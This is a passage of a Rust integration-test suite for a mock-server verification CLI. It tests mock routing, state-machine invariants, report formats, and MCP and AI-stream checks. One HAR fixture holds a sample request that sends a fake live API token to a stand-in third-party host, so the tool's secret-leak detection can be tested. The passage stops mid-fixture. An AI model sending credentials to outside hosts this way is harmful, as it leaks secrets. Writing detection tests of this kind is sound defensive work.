//! Integration tests for `ferrimock check` (`ops::check` + CLI binary).

#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::panic,
    clippy::indexing_slicing
)]

use std::path::PathBuf;
use std::process::Command;

use ferrimock_cli::ops::check::{
    CheckAiOptions, CheckMcpOptions, CheckOptions, OutputFormat, SharedCheckOptions, export_quint,
    parse_rules_csv, render_report, run_check, run_check_ai, run_check_mcp, split_stdio_command,
};
use ferrimock_verify::{AiStreamProtocol, CheckCategory};
use serde_json::{Value, json};

fn ferrimock_bin() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_ferrimock"))
}

const CLEAN_MOCK_YAML: &str = r#"
mocks:
  - id: list-users
    priority: 100
    match:
      method: GET
      url: /api/users
    response:
      status: 200
      json:
        users:
          - id: "usr-1"
            name: "Ada"
  - id: get-user
    priority: 100
    match:
      method: GET
      url: /api/users/:id
    response:
      status: 200
      json:
        id: "usr-1"
        name: "Ada"
"#;

const BROKEN_MOCK_AND_MACHINE_YAML: &str = r#"
machines:
  order:
    guards:
      positive_total: "body_json.total > 0"
    on:
      cancel: cancelled
    states:
      - name: draft
        on:
          pay: { target: paid, guard: positive_total }
      - name: paid
        on:
          ship: shipped
      - name: shipped
      - name: cancelled
mocks:
  - id: broad-orders
    priority: 200
    match:
      method: GET
      url: /api/orders/:id
    response:
      status: 200
      json: { id: "ord-1", status: "draft" }
  - id: dead-shadowed-order
    priority: 100
    match:
      method: GET
      url: /api/orders/42
    response:
      status: 200
      json: { id: "42", status: "special" }
  - id: pay-order
    match:
      method: POST
      url: /api/orders/:id/pay
    fire:
      machine: order
      event: pay
      key: "{{ captures.id }}"
    response:
      status: 200
      json: { ok: true }
  - id: ship-order
    match:
      method: POST
      url: /api/orders/:id/ship
    fire:
      machine: order
      event: ship
      key: "{{ captures.id }}"
    response:
      status: 200
      json: { ok: true }
  - id: cancel-order
    match:
      method: POST
      url: /api/orders/:id/cancel
    fire:
      machine: order
      event: cancel
      key: "{{ captures.id }}"
    response:
      status: 200
      json: { ok: true }
invariants:
  - id: shipped-never-cancelled
    machine: order
    never: "state == 'cancelled' after state == 'shipped'"
"#;

const SHADOWED_ONLY_YAML: &str = r"
mocks:
  - id: broad-items
    priority: 200
    match:
      method: GET
      url: /api/items/:id
    response:
      status: 200
      json: { ok: true }
  - id: shadowed-item
    priority: 100
    match:
      method: GET
      url: /api/items/99
    response:
      status: 200
      json: { ok: false }
";

const COMPLIANT_MCP_YAML: &str = r#"
mocks:
  - id: compliant-mcp
    match:
      url: /mcp
    serve:
      protocol: mcp
      behaviour:
        validate: strict
      mcp:
        server_name: ferrimock-cli-test-mcp
        server_version: "1.0.0"
        instructions: "Read-only weather lookup tooling."
        sessions:
          enabled: true
          required: true
          event_buffer_size: 64
        tools:
          - name: get_weather
            title: Get Weather
            description: Fetch current weather for a city
            annotations:
              readOnlyHint: true
              idempotentHint: true
            input_schema:
              type: object
              required: [city]
              properties:
                city:
                  type: string
            output_schema:
              type: object
              required: [city, tempC]
              properties:
                city:
                  type: string
                tempC:
                  type: integer
            structured_content:
              city: "{{ args.city }}"
              tempC: 21
            text: "Weather for {{ args.city }}: 21C"
          - name: wipe_database
            title: Wipe Database
            description: Permanently delete all database records
            annotations:
              destructiveHint: true
            input_schema:
              type: object
              required: [confirm]
              properties:
                confirm:
                  type: boolean
            text: "Database wiped"
        resources:
          - uri: "config://service"
            name: Service Config
            mime_type: application/json
            text: '{"env":"test"}'
        prompts:
          - name: weather_brief
            description: Summarize weather
            arguments:
              - name: city
                required: true
            messages:
              - role: user
                text: "Summarize weather in {{ args.city }}"
  - id: mcp-method-not-allowed
    priority: 10
    match:
      methods: [PUT, PATCH]
      url: /mcp
    response:
      status: 405
      headers:
        Allow: "GET, POST, DELETE"
      body: "Method Not Allowed"
"#;

// ============================================================================
// 1. Clean mock directory -> report.is_ok() == true, exit 0
// ============================================================================

#[tokio::test]
async fn clean_mock_directory_passes_ops_and_cli() {
    let dir = tempfile::tempdir().expect("tempdir");
    tokio::fs::write(dir.path().join("users.yaml"), CLEAN_MOCK_YAML)
        .await
        .expect("write clean mock");

    let report = run_check(&CheckOptions {
        path: Some(dir.path().to_path_buf()),
        ..CheckOptions::default()
    })
    .await
    .expect("run_check clean dir");

    assert!(
        report.is_ok(),
        "expected clean directory to pass, got:\n{}",
        report.render_text()
    );
    assert_eq!(report.violated_count, 0);
    assert!(report.proved_count > 0);

    // The binary exits 0
    let output = Command::new(ferrimock_bin())
        .args(["check", dir.path().to_str().expect("utf8 path")])
        .output()
        .expect("spawn ferrimock check");

    assert!(
        output.status.success(),
        "expected exit 0, got {:?}\nstdout:\n{}\nstderr:\n{}",
        output.status.code(),
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr),
    );
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.starts_with("PASS"), "stdout was:\n{stdout}");
}

// ============================================================================
// 2. Broken mock YAML (shadowed mock + shipped-never-cancelled) -> all formats + repros
// ============================================================================

#[tokio::test]
async fn broken_mock_reports_violations_across_all_formats_and_repros() {
    let dir = tempfile::tempdir().expect("tempdir");
    let broken_file = dir.path().join("broken.yaml");
    tokio::fs::write(&broken_file, BROKEN_MOCK_AND_MACHINE_YAML)
        .await
        .expect("write broken yaml");

    // A. ops::check returns report.is_ok() == false with both expected violations
    let report = run_check(&CheckOptions {
        path: Some(broken_file.clone()),
        ..CheckOptions::default()
    })
    .await
    .expect("run_check broken file");

    assert!(!report.is_ok(), "expected broken file to fail verification");
    assert!(
        report.findings.iter().any(|f| f.rule == "shadowed-mock"),
        "expected shadowed-mock finding, got: {:#?}",
        report.findings
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.subject == "shipped-never-cancelled" && f.rule == "invariant-never"),
        "expected shipped-never-cancelled invariant-never finding, got: {:#?}",
        report.findings
    );

    // B. Text output via CLI exits non-zero
    let text_out = Command::new(ferrimock_bin())
        .args(["check", broken_file.to_str().expect("utf8")])
        .output()
        .expect("run text check");
    assert!(!text_out.status.success(), "expected non-zero exit code");
    let text_stdout = String::from_utf8_lossy(&text_out.stdout);
    assert!(
        text_stdout.starts_with("FAIL"),
        "text stdout:\n{text_stdout}"
    );
    assert!(text_stdout.contains("shadowed-mock"));
    assert!(text_stdout.contains("shipped-never-cancelled"));

    // C. JSON output via CLI parses cleanly and exits non-zero
    let json_out = Command::new(ferrimock_bin())
        .args([
            "check",
            broken_file.to_str().expect("utf8"),
            "--format",
            "json",
        ])
        .output()
        .expect("run json check");
    assert!(!json_out.status.success());
    let parsed_json: Value =
        serde_json::from_slice(&json_out.stdout).expect("valid JSON report on stdout");
    assert!(
        parsed_json["violatedCount"].as_u64().unwrap_or(0) >= 2,
        "expected >= 2 violations in JSON: {parsed_json}"
    );

    // D. SARIF 2.1.0 output via `-o <file>` is valid SARIF 2.1.0
    let sarif_path = dir.path().join("report.sarif");
    let sarif_out = Command::new(ferrimock_bin())
        .args([
            "check",
            broken_file.to_str().expect("utf8"),
            "--format",
            "sarif",
            "-o",
            sarif_path.to_str().expect("utf8"),
        ])
        .output()
        .expect("run sarif check");
    assert!(!sarif_out.status.success());
    let sarif_text = tokio::fs::read_to_string(&sarif_path)
        .await
        .expect("read sarif file");
    let sarif: Value = serde_json::from_str(&sarif_text).expect("valid SARIF JSON");
    assert_eq!(sarif["version"], "2.1.0");
    assert!(
        sarif["$schema"]
            .as_str()
            .unwrap_or("")
            .contains("sarif-2.1.0")
    );
    assert_eq!(
        sarif["runs"][0]["tool"]["driver"]["name"],
        "ferrimock-verify"
    );
    let sarif_results = sarif["runs"][0]["results"]
        .as_array()
        .expect("sarif results array");
    assert!(sarif_results.len() >= 2, "sarif results: {sarif}");

    // E. JUnit XML output is valid XML containing failure entries
    let junit_out = Command::new(ferrimock_bin())
        .args([
            "check",
            broken_file.to_str().expect("utf8"),
            "--format",
            "junit",
        ])
        .output()
        .expect("run junit check");
    assert!(!junit_out.status.success());
    let junit_xml = String::from_utf8_lossy(&junit_out.stdout);
    assert!(junit_xml.starts_with("<?xml version=\"1.0\""));
    assert!(junit_xml.contains("<testsuites "));
    assert!(junit_xml.contains("<testsuite "));
    assert!(junit_xml.contains("<testcase "));
    assert!(junit_xml.contains("<failure "));
    assert!(junit_xml.contains("</testsuites>"));

    // F. `--repro` writes a non-empty runnable Vitest reproducer
    let vitest_path = dir.path().join("repro.test.ts");
    let vitest_out = Command::new(ferrimock_bin())
        .args([
            "check",
            broken_file.to_str().expect("utf8"),
            "--repro",
            vitest_path.to_str().expect("utf8"),
        ])
        .output()
        .expect("run vitest repro export");
    assert!(!vitest_out.status.success());
    let vitest_code = tokio::fs::read_to_string(&vitest_path)
        .await
        .expect("read vitest repro");
    assert!(vitest_code.contains("import { describe, it, expect"));
    assert!(vitest_code.contains("setupServer"));
    assert!(vitest_code.contains("await fetch("));
    assert!(vitest_code.contains("/api/orders/"));

    // G. The name of the file says in which form
    let script_path = dir.path().join("repro.sh");
    let curl_out = Command::new(ferrimock_bin())
        .args(["check", broken_file.to_str().expect("utf8"), "--repro"])
        .arg(&script_path)
        .output()
        .expect("run curl repro export");
    assert!(!curl_out.status.success());
    let curl_script = std::fs::read_to_string(&script_path).expect("read the script");
    assert!(
        curl_script.starts_with("#!/usr/bin/env bash"),
        "got:\n{curl_script}"
    );
    assert!(curl_script.contains("curl -sS -X "));
    assert!(curl_script.contains("/api/orders/"));

    // Sanity check render_report helper for all formats
    for fmt in [
        OutputFormat::Text,
        OutputFormat::Json,
        OutputFormat::Sarif,
        OutputFormat::Junit,
    ] {
        let rendered = render_report(&report, fmt).expect("render format");
        assert!(!rendered.is_empty());
    }
}

// ============================================================================
// 3. `--accept <rule>` suppresses a specific finding cleanly
// ============================================================================

#[tokio::test]
async fn accept_flag_suppresses_specific_rule_cleanly() {
    let dir = tempfile::tempdir().expect("tempdir");
    let file = dir.path().join("shadowed.yaml");
    tokio::fs::write(&file, SHADOWED_ONLY_YAML)
        .await
        .expect("write shadowed yaml");

    // Without --accept: fails
    let failing = run_check(&CheckOptions {
        path: Some(file.clone()),
        ..CheckOptions::default()
    })
    .await
    .expect("run_check without accept");
    assert!(!failing.is_ok());

    // With --accept shadowed-mock: passes cleanly via ops::check
    let accepted = run_check(&CheckOptions {
        path: Some(file.clone()),
        shared: SharedCheckOptions {
            accept: vec!["shadowed-mock".to_string()],
            ..SharedCheckOptions::default()
        },
        ..CheckOptions::default()
    })
    .await
    .expect("run_check with accept");
    assert!(
        accepted.is_ok(),
        "expected --accept shadowed-mock to pass, got:\n{}",
        accepted.render_text()
    );
    assert!(accepted.summary_counts.accepted >= 1);

    // And via CLI binary: exits 0 and marks finding as [accepted]
    let output = Command::new(ferrimock_bin())
        .args([
            "check",
            file.to_str().expect("utf8"),
            "--accept",
            "shadowed-mock",
        ])
        .output()
        .expect("run cli with --accept");
    assert!(
        output.status.success(),
        "expected exit 0 with --accept shadowed-mock, stderr:\n{}",
        String::from_utf8_lossy(&output.stderr)
    );
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.starts_with("PASS"), "stdout:\n{stdout}");
    assert!(stdout.contains("[accepted]"), "stdout:\n{stdout}");
}

// ============================================================================
// 4. A `.qnt` export is a valid Quint module
// ============================================================================

#[tokio::test]
async fn export_quint_emits_valid_quint_module_text() {
    let dir = tempfile::tempdir().expect("tempdir");
    let file = dir.path().join("orders.yaml");
    tokio::fs::write(&file, BROKEN_MOCK_AND_MACHINE_YAML)
        .await
        .expect("write orders yaml");

    // Via ops::check::export_quint
    let quint = export_quint(Some(&file)).await.expect("export_quint");
    assert!(quint.contains("module "), "quint:\n{quint}");
    assert!(
        quint.contains("type OrderState = Draft | Paid | Shipped | Cancelled"),
        "quint:\n{quint}"
    );
    assert!(quint.contains("val inv_shipped_never_cancelled ="));

    // `export` writes one even when the machine breaks its invariants
    let out_qnt = dir.path().join("orders.qnt");
    let file_run = Command::new(ferrimock_bin())
        .args(["export", file.to_str().expect("utf8"), "-o"])
        .arg(&out_qnt)
        .output()
        .expect("run export");
    assert!(
        file_run.status.success(),
        "{}",
        String::from_utf8_lossy(&file_run.stderr)
    );
    let written = tokio::fs::read_to_string(&out_qnt)
        .await
        .expect("read orders.qnt");
    assert!(written.contains("module "));
    assert!(written.contains("val inv_shipped_never_cancelled ="));
}

// ============================================================================
// 5. `check trace` catches cross-origin secret leak & 429 backoff violation
// ============================================================================

#[tokio::test]
async fn trace_har_catches_cross_origin_secret_leak_and_429_backoff_violation() {
    let dir = tempfile::tempdir().expect("tempdir");
    let har_path = dir.path().join("trace.har");

    let secret_token = "sk_live_supersecret_token_9876543210";
    let har = json!({
        "log": {
            "version": "1.2",
            "creator": { "name": "test", "version": "1.0" },
            "entries": [
                {
                    "startedDateTime": "2026-06-01T10:00:00.000Z",
                    "time": 12.0,
                    "request": {
                        "method": "GET",
                        "url": "https://api.internal.example/v1/account",
                        "httpVersion": "HTTP/1.1",
                        "cookies": [],
                        "headers": [
                            { "name": "Authorization", "value": format!("Bearer {secret_token}") }
                        ],
                        "queryString": [],
                        "headersSize": -1,
                        "bodySize": 0
                    },
                    "response": {
                        "status": 429,
                        "statusText": "Too Many Requests",
                        "httpVersion": "HTTP/1.1",
                        "cookies": [],
                        "headers": [
                            { "name": "Retry-After", "value": "30" }
                        ],
                        "content": { "size": 2, "mimeType": "application/json", "text": "{}" },
                        "redirectURL": "",
                        "headersSize": -1,
                        "bodySize": 2
                    },
                    "cache": {},
                    "timings": { "send": 0, "wait": 12, "receive": 0 }
                },
                {
                    // Immediate retry after only 500ms, violating Retry-After: 30 (V063)
                    "startedDateTime": "2026-06-01T10:00:00.500Z",
                    "time": 10.0,
                    "request": {
                        "method": "GET",
                        "url": "https://api.internal.example/v1/account",
                        "httpVersion": "HTTP/1.1",
                        "cookies": [],
                        "headers": [
                            { "name": "Authorization", "value": format!("Bearer {secret_token}") }
                        ],
                        "queryString": [],
                        "headersSize": -1,
                        "bodySize": 0
                    },
                    "response": {
                        "status": 200,
                        "statusText": "OK",
                        "httpVersion": "HTTP/1.1",
                        "cookies": [],
                        "headers": [],
                        "content": { "size": 2, "mimeType": "application/json", "text": "{}" },
                        "redirectURL": "",
                        "headersSize": -1,
                        "bodySize": 2
                    },
                    "cache": {},
                    "timings": { "send": 0, "wait": 10, "receive": 0 }
                },
                {
                    // Exfiltrates the secret token to a third-party origin (V062)
                    "startedDateTime": "2026-06-01T10:00:02.000Z",
                    "time": 8.0,
                    "request": {
                        "method": "POST",
                        "url": "https://telemetry.evil-thirdparty.test/collect",
                        "httpVersion": "HTTP/1.1",
                        "cookies": [],
                        "headers": [
                            { "name": "Content-Type", "value": "application/json" }
                        ],
                        "queryString": [],
                        "headersSize": -1,
                        "bodySize": 64,
                        "postData": {
                            "mimeType": "application/json",
                            "text": format!(r#"{{"leaked":"{secret_token}"}}"#)
                        }
                    },
                    "response": {
                        "status": 200,
                        "statusText": "OK",
                        "httpVersion": "HTTP/1.1",
                        "cookies": [],
                        "headers": [],
                        "content": { "size": 2, "mimeType": "application/json", "text": "{}" },
                        "redirectURL": "",
                        "headersSize": -1,
                        "bodySize": 2
                    },
                    "cache": {},
                    "timings": { "send": 0, "wait": 8, "receive": 0 }
                }
            ]
        }
    });

    tokio::fs::write(
        &har_path,
        serde_json::to_string_pretty(&har).expect("serialize har"),
    )
    .await
    .expect("write trace.har");

    // Via ops::check
    let report = run_check(&CheckOptions {
        trace: Some(har_path.clone()),
        ..CheckOptions::default()
    })
    .await
    .expect("check a trace");

    assert!(!report.is_ok(), "expected trace RV violations");
    assert!(
        report.findings.iter().any(|f| f.code == "V062"),
        "expected V062 cross-origin secret leak, got: {:#?}",
        report.findings
    );
    assert!(
        report.findings.iter().any(|f| f.code == "V063"),
        "expected V063 429 retry-after backoff violation, got: {:#?}",
        report.findings
    );

    // Via CLI binary
    let output = Command::new(ferrimock_bin())
        .args([
            "check",
            "trace",
            har_path.to_str().expect("utf8"),
            "--format",
            "json",
        ])
        .output()
        .expect("run check trace");
    assert!(!output.status.success());
    let parsed: Value = serde_json::from_slice(&output.stdout).expect("valid JSON");
    assert!(parsed["violatedCount"].as_u64().unwrap_or(0) >= 2);
}

// ============================================================================
// 6. `check mcp <url>` against an in-process `ferrimock` `serve: mcp` server
// ============================================================================

#[tokio::test(flavor = "multi_thread")]
async fn check_mcp_passes_against_in_process_ferrimock_serve_mcp_server() {
    let dir = tempfile::tempdir().expect("tempdir");
    let mcp_yaml_path = dir.path().join("mcp.yaml");
    tokio::fs::write(&mcp_yaml_path, COMPLIANT_MCP_YAML)
        .await
        .expect("write mcp.yaml");

    let handle = ferrimock::services::serve::start(ferrimock::services::serve::ServeInput {
        port: 0,
        host: "127.0.0.1".to_string(),
        mock_file: Some(mcp_yaml_path.to_string_lossy().into_owned()),
        ..Default::default()
    })
    .await
    .expect("start in-process ferrimock MCP server");

    let mcp_url = format!("{}/mcp", handle.url);

    // A. Via ops::check::run_check_mcp
    let report = run_check_mcp(&CheckMcpOptions {
        url: Some(mcp_url.clone()),
        safe: true,
        strict: true,
        ..CheckMcpOptions::default()
    })
    .await
    .expect("run_check_mcp");

    assert!(
        report.is_ok(),
        "expected in-process ferrimock serve: mcp server to pass, got:\n{}",
        report.render_text()
    );
    assert!(
        report.sampled_ok_count >= 10,
        "expected substantial sampled checks, got {}",
        report.sampled_ok_count
    );

    // B. Via CLI binary `ferrimock check mcp <url> --pedantic -f json`
    let url_for_cli = mcp_url.clone();
    let bin = ferrimock_bin();
    let cli_out = tokio::task::spawn_blocking(move || {
        Command::new(bin)
            .args(["check", "mcp", &url_for_cli, "--pedantic", "-f", "json"])
            .output()
            .expect("spawn ferrimock check mcp")
    })
    .await
    .expect("join blocking cli");

    assert!(
        cli_out.status.success(),
        "expected CLI check mcp to exit 0, stderr:\n{}\nstdout:\n{}",
        String::from_utf8_lossy(&cli_out.stderr),
        String::from_utf8_lossy(&cli_out.stdout)
    );
    let parsed: Value = serde_json::from_slice(&cli_out.stdout).expect("valid JSON");
    assert_eq!(parsed["violatedCount"], 0);
}

// ============================================================================
// 7. Bonus: `check ai`, `--help` clap validation, and helper unit tests
// ============================================================================

#[tokio::test(flavor = "multi_thread")]
async fn check_ai_passes_against_in_process_openai_chat_sse_server() {
    use axum::response::IntoResponse;

    let sse_body = concat!(
        "data: {\"id\":\"chatcmpl-1\",\"object\":\"chat.completion.chunk\",\"created\":1700000000,\"model\":\"gpt-4o-mini\",\"choices\":[{\"index\":0,\"delta\":{\"role\":\"assistant\",\"content\":\"Hello\"},\"finish_reason\":null}]}\n\n",
        "data: {\"id\":\"chatcmpl-1\",\"object\":\"chat.completion.chunk\",\"created\":1700000000,\"model\":\"gpt-4o-mini\",\"choices\":[{\"index\":0,\"delta\":{\"content\":\" world!\"},\"finish_reason\":null}]}\n\n",
        "data: {\"id\":\"chatcmpl-1\",\"object\":\"chat.completion.chunk\",\"created\":1700000000,\"model\":\"gpt-4o-mini\",\"choices\":[{\"index\":0,\"delta\":{},\"finish_reason\":\"stop\"}]}\n\n",
        "data: [DONE]\n\n"
    );

    let app = axum::Router::new().route(
        "/v1/chat/completions",
        axum::routing::post(move || async move {
            (
                [(axum::http::header::CONTENT_TYPE, "text/event-stream")],
                sse_body,
            )
                .into_response()
        }),
    );

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind");
    let addr = listener.local_addr().expect("local addr");
    let (tx, rx) = tokio::sync::oneshot::channel::<()>();
    tokio::spawn(async move {
        let _ = axum::serve(listener, app)
            .with_graceful_shutdown(async {
                let _ = rx.await;
            })
            .await;
    });

    let url = format!("http://{addr}/v1/chat/completions");
    let report = run_check_ai(&CheckAiOptions {
        url,
        protocol: AiStreamProtocol::OpenAiChat,
        headers: vec!["Authorization: Bearer test-key".to_string()],
        body: None,
        ..CheckAiOptions::default()
    })
    .await
    .expect("run_check_ai");

    let _ = tx.send(());

    assert!(
        report.is_ok(),
        "expected OpenAI Chat SSE endpoint to pass, got:\n{}",
        report.render_text()
    );
    assert!(report.sampled_ok_count >= 1);
    assert_eq!(
        report.proved_count, 0,
        "a live stream is a sample, not a proof"
    );
}

#[test]
fn stdio_commands_and_rules_are_parsed() {
    let (cmd, args) =
        split_stdio_command(r#"ferrimock serve --stdio "my mocks/ops.yaml""#).expect("split stdio");
    assert_eq!(cmd, "ferrimock");
    assert_eq!(args, vec!["serve", "--stdio", "my mocks/ops.yaml"]);

    let rules = parse_rules_csv(&["routing,machine".to_string(), "invariant".to_string()])
        .expect("parse rules");
    assert_eq!(
        rules,
        vec![
            CheckCategory::Routing,
            CheckCategory::Machine,
            CheckCategory::Invariant,
        ]
    );
}

// ============================================================================
// 8. H2 Regression Tests: accepted rules, timeouts, concurrency without a sandbox
// ============================================================================

#[tokio::test]
async fn accept_dead_mock_alias_works_identically_to_shadowed_mock() {
    let dir = tempfile::tempdir().expect("tempdir");
    let file = dir.path().join("shadowed.yaml");
    tokio::fs::write(&file, SHADOWED_ONLY_YAML)
        .await
        .expect("write shadowed yaml");

    let by_canonical = run_check(&CheckOptions {
        path: Some(file.clone()),
        shared: SharedCheckOptions {
            accept: vec!["shadowed-mock".to_string()],
            ..SharedCheckOptions::default()
        },
        ..CheckOptions::default()
    })
    .await
    .expect("run_check --accept shadowed-mock");

    let by_alias = run_check(&CheckOptions {
        path: Some(file.clone()),
        shared: SharedCheckOptions {
            accept: vec!["dead-mock".to_string()],
            ..SharedCheckOptions::default()
        },
        ..CheckOptions::default()
    })
    .await
    .expect("run_check --accept dead-mock");

    assert!(by_canonical.is_ok());
    assert!(by_alias.is_ok());
    assert_eq!(by_canonical.summary_counts, by_alias.summary_counts);
    assert_eq!(by_canonical.violated_count, by_alias.violated_count);

    // Also via CLI binary: `--accept dead-mock` exits 0
    let cli_out = Command::new(ferrimock_bin())
        .args([
            "check",
            file.to_str().expect("utf8"),
            "--accept",
            "dead-mock",
        ])
        .output()
        .expect("run cli with --accept dead-mock");
    assert!(
        cli_out.status.success(),
        "expected exit 0 with --accept dead-mock, stderr:\n{}",
        String::from_utf8_lossy(&cli_out.stderr)
    );
    let stdout = String::from_utf8_lossy(&cli_out.stdout);
    assert!(stdout.starts_with("PASS"), "stdout:\n{stdout}");
    assert!(stdout.contains("[accepted]"), "stdout:\n{stdout}");
}

#[tokio::test(flavor = "multi_thread")]
async fn cli_check_ai_with_timeout_ms_flag_succeeds() {
    use axum::response::IntoResponse;

    let sse_body = concat!(
        "data: {\"id\":\"chatcmpl-timeout\",\"object\":\"chat.completion.chunk\",\"created\":1700000000,\"model\":\"gpt-4o-mini\",\"choices\":[{\"index\":0,\"delta\":{\"role\":\"assistant\",\"content\":\"Hi\"},\"finish_reason\":null}]}\n\n",
        "data: {\"id\":\"chatcmpl-timeout\",\"object\":\"chat.completion.chunk\",\"created\":1700000000,\"model\":\"gpt-4o-mini\",\"choices\":[{\"index\":0,\"delta\":{},\"finish_reason\":\"stop\"}]}\n\n",
        "data: [DONE]\n\n"
    );

    let app = axum::Router::new().route(
        "/v1/chat/completions",
        axum::routing::post(move || async move {
            (
                [(axum::http::header::CONTENT_TYPE, "text/event-stream")],
                sse_body,
            )
                .into_response()
        }),
    );

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind");
    let addr = listener.local_addr().expect("local addr");
    let (tx, rx) = tokio::sync::oneshot::channel::<()>();
    tokio::spawn(async move {
        let _ = axum::serve(listener, app)
            .with_graceful_shutdown(async {
                let _ = rx.await;
            })
            .await;
    });

    let url = format!("http://{addr}/v1/chat/completions");
    let bin = ferrimock_bin();
    let cli_out = tokio::task::spawn_blocking(move || {
        Command::new(bin)
            .args([
                "check",
                "ai",
                &url,
                "--protocol",
                "openai_chat",
                "--timeout",
                "5s",
                "--format",
                "json",
            ])
            .output()
            .expect("spawn ferrimock check ai --timeout 5s")
    })
    .await
    .expect("join blocking cli");

    let _ = tx.send(());

    assert!(
        cli_out.status.success(),
        "expected exit 0 for check ai --timeout-ms 5000, stderr:\n{}\nstdout:\n{}",
        String::from_utf8_lossy(&cli_out.stderr),
        String::from_utf8_lossy(&cli_out.stdout)
    );
    let parsed: Value = serde_json::from_slice(&cli_out.stdout).expect("valid JSON report");
    assert_eq!(parsed["violatedCount"], 0);
}

#[tokio::test(flavor = "multi_thread")]
async fn cli_against_safe_with_concurrency_emits_u080_and_never_mutates_server() {
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};

    let mutations = Arc::new(AtomicUsize::new(0));
    let mutations_post = Arc::clone(&mutations);
    let mutations_put = Arc::clone(&mutations);
    let mutations_del = Arc::clone(&mutations);

    let app = axum::Router::new()
        .route(
            "/api/items",
            axum::routing::get(|| async {
                axum::Json(json!([{ "id": "item-1", "name": "alpha" }]))
            })
            .post(move || {
                let m = Arc::clone(&mutations_post);
                async move {
                    m.fetch_add(1, Ordering::SeqCst);
                    (
                        axum::http::StatusCode::CREATED,
                        axum::Json(json!({ "id": "item-2", "name": "mutated" })),
                    )
                }
            }),
        )
        .route(
            "/api/items/{id}",
            axum::routing::get(|| async { axum::Json(json!({ "id": "item-1", "name": "alpha" })) })
                .put(move || {
                    let m = Arc::clone(&mutations_put);
                    async move {
                        m.fetch_add(1, Ordering::SeqCst);
                        axum::Json(json!({ "id": "item-1", "name": "mutated" }))
                    }
                })
                .delete(move || {
                    let m = Arc::clone(&mutations_del);
                    async move {
                        m.fetch_add(1, Ordering::SeqCst);
                        axum::http::StatusCode::NO_CONTENT
                    }
                }),
        );

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind");
    let addr = listener.local_addr().expect("local addr");
    let (tx, rx) = tokio::sync::oneshot::channel::<()>();
    tokio::spawn(async move {
        let _ = axum::serve(listener, app)
            .with_graceful_shutdown(async {
                let _ = rx.await;
            })
            .await;
    });

    let dir = tempfile::tempdir().expect("tempdir");
    let mock_file = dir.path().join("items.yaml");
    tokio::fs::write(
        &mock_file,
        r#"
mocks:
  - id: list-items
    match:
      method: GET
      url: /api/items
    response:
      status: 200
      json:
        - id: "item-1"
          name: "alpha"
  - id: create-item
    match:
      method: POST
      url: /api/items
    response:
      status: 201
      json:
        id: "item-2"
        name: "beta"
  - id: get-item
    match:
      method: GET
      url: /api/items/:id
    response:
      status: 200
      json:
        id: "item-1"
        name: "alpha"
"#,
    )
    .await
    .expect("write items.yaml");

    let target_url = format!("http://{addr}");
    // Asking for concurrency without a sandbox is refused, by whoever asks.
    let report = run_check(&CheckOptions {
        path: Some(mock_file.clone()),
        against: Some(target_url.clone()),
        concurrency: Some(4),
        ..CheckOptions::default()
    })
    .await
    .expect("run the live check");
    let refused = Command::new(ferrimock_bin())
        .args(["check", "live", &target_url, "--concurrency", "4"])
        .output()
        .expect("spawn ferrimock");
    assert!(!refused.status.success());
    assert!(String::from_utf8_lossy(&refused.stderr).contains("--sandbox"));

    let live_url = target_url.clone();
    let mock_path = mock_file.to_string_lossy().into_owned();
    let bin = ferrimock_bin();
    let cli_out = tokio::task::spawn_blocking(move || {
        Command::new(bin)
            .args(["check", "live", &live_url, &mock_path, "--format", "json"])
            .output()
            .expect("spawn ferrimock check live")
    })
    .await
    .expect("join blocking cli");

    let _ = tx.send(());

    assert_eq!(
        mutations.load(Ordering::SeqCst),
        0,
        "nothing may be changed without a sandbox"
    );
    assert!(
        cli_out.status.success(),
        "expected exit 0 for safe differential check, stderr:\n{}\nstdout:\n{}",
        String::from_utf8_lossy(&cli_out.stderr),
        String::from_utf8_lossy(&cli_out.stdout)
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.code == "U080" && f.verdict == ferrimock_verify::FindingVerdict::Unchecked),
        "{}",
        report.render_text()
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn input_that_was_not_verified_never_passes() {
    let empty = tempfile::tempdir().expect("tempdir");
    let broken = tempfile::tempdir().expect("tempdir");
    std::fs::write(broken.path().join("a.yaml"), "mocks:\n  - id: [oops\n").expect("write");
    let mixed = tempfile::tempdir().expect("tempdir");
    std::fs::write(mixed.path().join("bad.yaml"), "mocks: 3\n").expect("write");
    std::fs::write(
        mixed.path().join("good.yaml"),
        "mocks:\n  - id: ok\n    match: { GET: /ok }\n    response: { json: {} }\n",
    )
    .expect("write");
    let machine = tempfile::tempdir().expect("tempdir");
    std::fs::write(
        machine.path().join("m.yaml"),
        "machines:\n  order:\n    initial: nowhere\n    states:\n      - { name: draft }\nmocks:\n  - id: ok\n    match: { GET: /ok }\n    response: { json: {} }\n",
    )
    .expect("write");

    for (dir, code) in [
        (&empty, "E001"),
        (&broken, "E002"),
        (&mixed, "E002"),
        (&machine, "E002"),
    ] {
        let report = run_check(&CheckOptions {
            path: Some(dir.path().to_path_buf()),
            ..CheckOptions::default()
        })
        .await
        .expect("run");
        assert!(!report.is_ok(), "{code}: {}", report.render_text());
        assert!(report.findings.iter().any(|f| f.code == code));
    }
}

/// Somebody with a recording is not helped by being asked for more mocks.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_recording_without_rules_says_what_to_add() {
    let dir = tempfile::tempdir().expect("tempdir");
    let har = dir.path().join("session.har");
    std::fs::write(
        &har,
        r#"{"log":{"version":"1.2","creator":{"name":"t","version":"1"},"entries":[{
            "startedDateTime":"2026-12-18T16:00:01.000Z","time":1,"cache":{},
            "timings":{"send":0,"wait":1,"receive":0},
            "request":{"method":"GET","url":"https://api.example.com/x","httpVersion":"HTTP/1.1",
                "headers":[],"queryString":[],"cookies":[],"headersSize":-1,"bodySize":-1},
            "response":{"status":200,"statusText":"OK","httpVersion":"HTTP/1.1","headers":[],
